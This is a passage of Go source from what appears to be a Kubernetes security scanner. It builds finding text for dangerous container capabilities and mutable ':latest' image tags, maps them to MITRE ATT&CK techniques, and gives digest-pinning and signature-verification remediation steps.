		return "They open an `AF_PACKET` raw socket, sniff every packet on the pod's interface (including cleartext credentials over HTTP / non-mTLS gRPC), or ARP-spoof a sibling pod's gateway."
	case "AUDIT_WRITE":
		return "They forge entries in the kernel audit log (`auditd`-fed SIEMs ingest these) to fabricate evidence or bury legitimate access logs."
	default:
		return fmt.Sprintf("They exercise the `CAP_%s` primitive (varies by capability) to bypass a control the container would otherwise be subject to.", capName)
	}
}

// capabilityMitreTechniques picks the closest-fit MITRE ATT&CK techniques for a
// given capability. Defaults to T1611/T1068 (escape + privesc) which cover almost
// every capability on the dangerous list.
func capabilityMitreTechniques(capName string) []models.MitreTechnique {
	base := []models.MitreTechnique{mitreT1611, mitreT1068}
	switch capName {
	case "SYS_PTRACE":
		// Process discovery + credential dumping via /proc/*/mem.
		return append(base, mitreT1057, mitreT1552_001)
	case "DAC_OVERRIDE":
		return append(base, mitreT1552_001, mitreT1083)
	case "NET_ADMIN", "NET_RAW":
		return append(base, mitreT1040, mitreT1046)
	case "AUDIT_WRITE":
		// Defense-evasion; closest existing entry is T1548_001 (Setuid/Setgid)
		// for the privilege-bypass family; we keep base + that for now.
		return append(base, mitreT1548_001)
	case "BPF":
		return append(base, mitreT1040)
	}
	return base
}

func contentImageLatest001(kind, namespace, name, container, image string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	return ruleContent{
		Title: fmt.Sprintf("Container `%s` uses mutable image tag `%s` in `%s/%s/%s`", container, image, kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Container `%s` in `%s/%s/%s` references the image `%s` using a mutable tag (either `:latest` or no tag, which Kubernetes resolves to `:latest`). Mutable tags break two safety properties: (1) the same manifest produces non-deterministic deployments, since the tag may resolve to different content on different days; (2) there is no cryptographic binding between the manifest and the image content actually run, so registry-side or in-flight tampering cannot be detected.\n\n"+
			"This is a defense-evasion / supply-chain hygiene finding rather than an active exploit. Image digests (`@sha256:<hex>`) are immutable: the digest is computed over the manifest content, so any change yields a different digest. SLSA, Sigstore Cosign, and admission controllers like Kyverno or Connaisseur are the modern controls; pinning to a digest is the prerequisite for verifying signatures.\n\n"+
			"A public package compromise (Codecov-style or PyPI-typosquat scenarios, or the 2024 ultralytics PyPI compromise) can republish `image:latest` with malicious code; clusters with `imagePullPolicy: Always` and `:latest` silently pick it up. Pinning to a digest turns a silent supply-chain attack into a noisy CI failure.",
			container, kind, namespace, name, image),
		Impact: "Non-deterministic deployments and silent ingestion of upstream supply-chain compromises; disables digest-based verification and signature checking.",
		AttackScenario: []string{
			"Attacker compromises an upstream image (registry credential leak, typosquat, or maintainer takeover).",
			"Pushes `vendor/app:latest` with a malicious additional layer.",
			"Target cluster's pod restarts and `imagePullPolicy: Always` re-pulls the tag, getting the new digest silently.",
			"Malicious code runs under the workload's existing RBAC/secrets context.",
			"Without digest pinning or signature verification, defenders have no signal until detection-tier tools fire on the malicious behavior.",
		},
		Remediation: "Pin every image to an immutable digest (`@sha256:...`) and verify signatures at admission.",
		RemediationSteps: []string{
			"Resolve the digest: `crane digest <ref>` or `docker buildx imagetools inspect <image>:<tag>`. Update manifests to `image: <repo>@sha256:<digest>` (you may keep the tag for documentation: `image: <repo>:1.2.3@sha256:<digest>`).",
			"Set `imagePullPolicy: IfNotPresent` (digest pinning makes Always unnecessary). For images that absolutely must float, apply a Kyverno policy that rejects `:latest`.",
			"Sign images at build time with Sigstore Cosign and enforce verification at admission with Connaisseur, Kyverno's `verifyImages` rule, or sigstore-policy-controller.",
			fmt.Sprintf("Validate: `kubectl get %s/%s -n %s -o jsonpath='{.spec.template.spec.containers[*].image}'` contains `@sha256:`.", strings.ToLower(kind), name, namespace),
		},
		LearnMore: []models.Reference{
			{Title: "Kubernetes — Images", URL: "https://kubernetes.io/docs/concepts/containers/images/"},
			{Title: "Sigstore Cosign", URL: "https://docs.sigstore.dev/cosign/overview/"},
			{Title: "Connaisseur — Verify Container Image Signatures", URL: "https://sse-secure-systems.github.io/connaisseur/v2.0.0/"},
			{Title: "SLSA Framework", URL: "https://slsa.dev/"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1525, mitreT1195_002, mitreT1554},
	}
}
